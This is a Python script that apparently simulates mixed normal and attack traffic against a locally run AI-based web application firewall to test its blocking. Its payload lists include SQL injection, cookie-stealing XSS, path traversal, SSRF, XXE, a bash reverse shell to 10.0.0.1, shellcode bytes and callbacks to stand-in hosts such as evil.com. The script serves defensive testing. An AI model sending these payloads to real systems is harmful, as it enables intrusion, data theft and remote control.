import time
import random
import requests
import threading
import sys

base_url = "http://localhost:8000"

print("🔥 AI Agentic WAF Traffic Simulator 🔥")
print("Generating high-volume traffic to test Agentic & SHAP logic...\n")

try:
    requests.get(f"{base_url}/")
except Exception:
    print(f"Error: Could not reach WAF at {base_url}. Please ensure Uvicorn is running.")
    sys.exit(1)

# ─────────────────────────────────────────────
# ATTACK PAYLOAD LIBRARIES
# ─────────────────────────────────────────────

DOS_PAYLOADS = [
    "?" + "A" * random.randint(5000, 10000),                          # Large param flood
    "?q=" + "%00" * 500,                                               # Null byte flood
    "?search=" + "x" * 8000,                                          # GET buffer stress
    "?id=1&id=2&id=3&" * 100,                                         # Param repetition
    "?slow=1&sleep=10",                                                # Slow request hint
]

EXPLOIT_PAYLOADS = [
    "?id=1' UNION SELECT NULL,username,password FROM users--",
    "?id=1; DROP TABLE users;--",
    "?user=admin'--",
    "?id=1 AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
    "?id=1 OR SLEEP(5)--",
    "?id=1' AND extractvalue(1,concat(0x7e,(SELECT version())))--",
    "?passwd=' OR '1'='1",
    "?q=1;EXEC xp_cmdshell('whoami')--",
]

FUZZER_PAYLOADS = [
    "?input=" + "".join(random.choices("!@#$%^&*()<>{}[]|\\;:'\"", k=200)),
    "?q=\x00\x01\x02\x03\x04\x05",                                   # Binary/control chars
    "?id=" + "Z" * random.randint(500, 2000),                         # Oversized input
    "?val=NaN&val2=Infinity&val3=undefined",                          # Type confusion
    "?test=" + "%ff%fe" * 100,                                        # Invalid UTF-8
    "?a[]=1&a[]=2&a[b][c]=3",                                         # Nested param fuzzing
    "?x=true&x=false&x=null",                                         # Bool confusion
]

GENERIC_PAYLOADS = [
    "?file=../../../../etc/passwd",                                   # Path traversal
    "?file=..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",       # Windows traversal
    "?url=http://169.254.169.254/latest/meta-data/",                  # SSRF - AWS metadata
    "?redirect=http://evil.com",                                      # Open redirect
    "?template={{7*7}}",                                              # SSTI
    "?template={{''.class.mro[1].subclasses()}}",                   # SSTI Python
    "?xml=<!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]>", # XXE
]

XSS_PAYLOADS = [
    f"?search=<script>alert('XSS-{random.randint(1,99)}')</script>",
    "?q=<img src=x onerror=alert(1)>",
    "?input=<svg onload=alert(document.cookie)>",
    "?msg=<iframe src='javascript:alert(1)'>",
    "?name=<body onload=alert('xss')>",
]

RECON_PAYLOADS = [
    "/.git/config",
    "/.env",
    "/admin",
    "/phpmyadmin",
    "/wp-login.php",
    "/server-status",
    "/.htaccess",
    "/api/v1/users",
    "/actuator/env",
    "/config.php.bak",
    "/?XDEBUG_SESSION_START=1",
    "/robots.txt",
    "/sitemap.xml",
    "/.DS_Store",
]

ANALYSIS_PAYLOADS = [
    "?debug=true&verbose=1",
    "?trace=1&profiler=on",
    "?error=show&display_errors=1",
    "?lang=../../../../etc/passwd%00",
    "?page=php://filter/convert.base64-encode/resource=index.php",
    "?source=1&show_source=true",
]

BACKDOOR_PAYLOADS = [
    "?cmd=cat /etc/passwd",
    "?cmd=ls -la /var/www/",
    "?exec=whoami",
    "?system=id",
    "?shell=bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
    "?c=phpinfo()",
    "?eval=base64_decode('d2hvYW1p')",
]

SHELLCODE_PAYLOADS = [
    "?payload=" + "%90" * 200 + "%31%c0%50%68//sh%68/bin%89%e3%50%53%89%e1%99%b0%0b%cd%80",
    "?buf=" + "\\x90" * 100 + "\\xcc" * 20,
    "?input=" + "%u9090%u9090%ucbd3%u7801%uef0b%u8e84",
    "?overflow=" + "\\x41" * 1024 + "\\x42\\x42\\x42\\x42",
    "?sc=" + "4831c04831ff4831f64831d24831db" * 5,
]

WORM_PAYLOADS = [
    "?ref=http://malware-host.com/worm.exe",
    "?update=http://c2-server.net/payload",
    "?ping=http://botnet.xyz/register?id=" + str(random.randint(1000, 9999)),
    "?download=ftp://dropper.net/shell.php",
    "?cb=http://evil.com/collect?data=steal",
]

# ─────────────────────────────────────────────
# REQUEST SENDER
# ─────────────────────────────────────────────

def send_request(attack_type="normal", ip_id=1):
    target_url = f"{base_url}/external/resource"
    headers = {
        "User-Agent": f"Mozilla/5.0 (Bot {random.randint(100, 999)})",
        "X-Forwarded-For": f"192.168.1.{ip_id}"
    }

    try:
        if attack_type == "normal":
            paths = ["/home", "/profile", "/products", "/about", "/contact"]
            path = random.choice(paths)
            res = requests.get(f"{target_url}{path}", headers=headers)
            print(f"🟢 [NORMAL]       IP .1.{ip_id} | Path: {path} | Status: {res.status_code}")

        elif attack_type == "dos":
            path = random.choice(DOS_PAYLOADS)
            res = requests.get(f"{target_url}{path}", headers=headers,
                               data="X" * random.randint(10000, 50000))
            _print_attack("DOS", ip_id, path, res.status_code)

        elif attack_type == "exploit":
            path = random.choice(EXPLOIT_PAYLOADS + XSS_PAYLOADS)
            method = random.choice(["GET", "POST"])
            if method == "POST":
                res = requests.post(f"{target_url}{path}", headers=headers,
                                    json={"payload": "A" * random.randint(100, 1000)})
            else:
                res = requests.get(f"{target_url}{path}", headers=headers)
            _print_attack("EXPLOIT", ip_id, path, res.status_code)

        elif attack_type == "fuzzer":
            path = random.choice(FUZZER_PAYLOADS)
            res = requests.get(f"{target_url}{path}", headers=headers)
            _print_attack("FUZZER", ip_id, path, res.status_code)

        elif attack_type == "generic":
            path = random.choice(GENERIC_PAYLOADS)
            res = requests.get(f"{target_url}{path}", headers=headers)
            _print_attack("GENERIC", ip_id, path, res.status_code)

        elif attack_type == "recon":
            path = random.choice(RECON_PAYLOADS)
            res = requests.get(f"{base_url}{path}", headers=headers)
            _print_attack("RECON", ip_id, path, res.status_code)

        elif attack_type == "analysis":
            path = random.choice(ANALYSIS_PAYLOADS)
            res = requests.get(f"{target_url}{path}", headers=headers)
            _print_attack("ANALYSIS", ip_id, path, res.status_code)

        elif attack_type == "backdoor":
            path = random.choice(BACKDOOR_PAYLOADS)
            res = requests.get(f"{target_url}{path}", headers=headers)
            _print_attack("BACKDOOR", ip_id, path, res.status_code)

        elif attack_type == "shellcode":
            path = random.choice(SHELLCODE_PAYLOADS)
            res = requests.post(f"{target_url}", headers=headers,
                                data=path.encode("utf-8", errors="replace"))
            _print_attack("SHELLCODE", ip_id, path, res.status_code)

        elif attack_type == "worm":
            path = random.choice(WORM_PAYLOADS)
            res = requests.get(f"{target_url}{path}", headers=headers)
            _print_attack("WORM", ip_id, path, res.status_code)

    except Exception:
        pass


def _print_attack(label, ip_id, path, status_code):
    icon = "🔴"
    result = "BLOCKED" if status_code == 403 else f"STATUS {status_code}"
    short_path = (path[:35] + "...") if len(path) > 35 else path
    print(f"{icon} [{label:<12}] IP .1.{ip_id} | {short_path:<38} | {result}")


# ─────────────────────────────────────────────
# ATTACK STORM (burst from single IP)
# ─────────────────────────────────────────────

def attack_storm(ip_id, count=10):
    storm_types = ["dos", "exploit", "fuzzer", "backdoor", "shellcode", "worm"]
    print(f"\n⚡ STORM ALERT: Burst from IP 192.168.1.{ip_id} ⚡\n")
    for _ in range(count):
        send_request(attack_type=random.choice(storm_types), ip_id=ip_id)
        time.sleep(0.02)


# ─────────────────────────────────────────────
# ATTACK TYPE WEIGHTS
# ─────────────────────────────────────────────

ATTACK_TYPES = [
    ("normal",    0.30),
    ("dos",       0.10),
    ("exploit",   0.12),
    ("fuzzer",    0.10),
    ("generic",   0.08),
    ("recon",     0.08),
    ("analysis",  0.05),
    ("backdoor",  0.05),
    ("shellcode", 0.05),
    ("worm",      0.05),
    ("storm",     0.02),
]

types, weights = zip(*ATTACK_TYPES)

# ─────────────────────────────────────────────
# MAIN SIMULATION LOOP
# ─────────────────────────────────────────────

for i in range(200):
    ip_index = random.randint(1, 15)
    chosen = random.choices(types, weights=weights, k=1)[0]

    if chosen == "storm":
        threading.Thread(
            target=attack_storm,
            args=(ip_index, random.randint(10, 25))
        ).start()
        time.sleep(0.2)
    else:
        send_request(attack_type=chosen, ip_id=ip_index)
        time.sleep(0.05 if chosen == "normal" else 0.1)

print("\n✅ All simulation waves dispatched. Monitor your dashboard for Agentic decisions.")